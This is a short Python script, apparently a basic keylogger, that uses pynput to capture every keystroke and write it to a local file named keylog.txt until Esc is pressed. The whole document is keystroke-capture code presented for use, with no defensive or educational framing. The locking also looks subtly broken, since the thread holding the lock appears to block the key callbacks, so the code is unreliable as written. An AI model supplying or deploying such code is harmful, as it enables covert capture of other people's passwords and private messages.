from pynput import keyboard
import threading

class KeyLogger:
    def __init__(self):
        self.log = open('keylog.txt', 'w')
        self.lock = threading.Lock()

    def on_press(self, key):
        with self.lock:
            try:
                self.log.write(str(key.char) + '\n')
            except AttributeError:
                if key == keyboard.Key.space:
                    self.log.write(' ')
                elif key == keyboard.Key.enter:
                    self.log.write('\n')
                elif key == keyboard.Key.backspace:
                    self.log.write('\x08')

    def on_release(self, key):
        with self.lock:
            if key == keyboard.Key.esc:
                # Stop listener
                return False

    def start_listener(self):
        with self.lock:
            self.listener = keyboard.Listener(on_press=self.on_press, on_release=self.on_release)
            self.listener.start()
            self.listener.join()

def main():
    key_logger = KeyLogger()
    print("Keylogger started. Press Esc to stop.")
    key_logger.start_listener()

if __name__ == "__main__":
    main()
